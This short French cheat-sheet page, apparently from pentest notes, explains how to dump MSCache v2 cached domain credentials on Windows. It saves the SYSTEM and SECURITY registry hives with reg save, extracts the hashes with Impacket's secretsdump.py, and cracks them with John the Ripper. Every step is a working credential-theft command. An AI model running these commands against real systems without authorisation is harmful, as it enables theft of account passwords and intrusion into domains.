---
icon: key
---

# Extraction MSCache depuis les ruches de registre

### Sauvegarder les ruches nécessaires

Depuis Windows :

```bash
reg save hklm\system system.save
```

Puis :

```bash
reg save hklm\security security.save
```

On transfère ensuite les fichiers vers Linux.

### Extraction avec Impacket

Sur Linux :

```bash
secretsdump.py -system system.save -security security.save LOCAL
```

Cette commande extrait les informations MSCache dans un format exploitable.

<figure><img src="../../.gitbook/assets/image (3307).png" alt=""><figcaption></figcaption></figure>

### Crack avec John

Pour cracker un hash MSCache v2 avec John :

```bash
john --format=mscash2 hash
```

<figure><img src="../../.gitbook/assets/image (3308).png" alt=""><figcaption></figcaption></figure>
